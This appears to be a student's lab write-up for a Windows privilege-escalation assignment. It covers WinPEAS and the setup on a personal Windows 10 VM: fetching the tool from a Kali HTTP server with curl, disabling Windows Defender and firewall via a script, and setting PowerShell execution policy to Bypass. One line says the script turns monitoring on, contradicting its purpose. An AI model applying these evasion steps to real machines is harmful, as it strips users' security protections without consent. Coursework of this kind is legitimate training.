## Overview

After completing this assignment, I will be able to:

- Run WinPEAS to enumerate a Windows 10 system for misconfigurations
- Interpret WinPEAS output to identify privilege escalation vectors
- Analyze common Windows privilege escalation paths
- Understand remediation strategies for identified vulnerabilities
- Exploit local privilege escalation vulnerabilities

## WinPEAS

The main tool that will be used for this is [WinPEAS](https://github.com/peass-ng/PEASS-ng) or Windows Privilege Escalation Awesome Scripts. This is a open source auditing tool that automates the process of identifying privilege escalation paths on Windows systems. It checks for Kernel vulnerabilities, Misconfigured services, Unquoted service paths, Insecure file/folder permissions, Stored credentials, ALwaysInstallElevated registry settings, Scheduled tasks, Insecure GUI applications, and even more.

## Setup

I will be running commands as Administrator on my Windows 10 VM.

Using Kali as a hotspot to pickup any files is a smart idea, running python3 -m http.server 8000 on kali creates a open port for you to curl into to grab files **Make sure you run this where the file you want is actual location to make it more easy**

Then in cmd ran "curl http://10.0.17.36:8000/winPEAS.bat -o winPEAS.bat" it saved the .bat in the current dirrectory which was C:\Users\champuser

I ran into a issue where Windows Defender would just delete winPEAS, my solution was to turn it off, I create a very basic .ps1 script called [WinUnsecure.ps1](https://github.com/jacob-greeley/EthHack/blob/main/WinUnsecure.ps1) this turns on real time monitoring and domain, private, and public firewall.

Ran "Set-ExecutionPolicy -Scope CurrentUser -ExecutionPolicy Bypass" and type Y


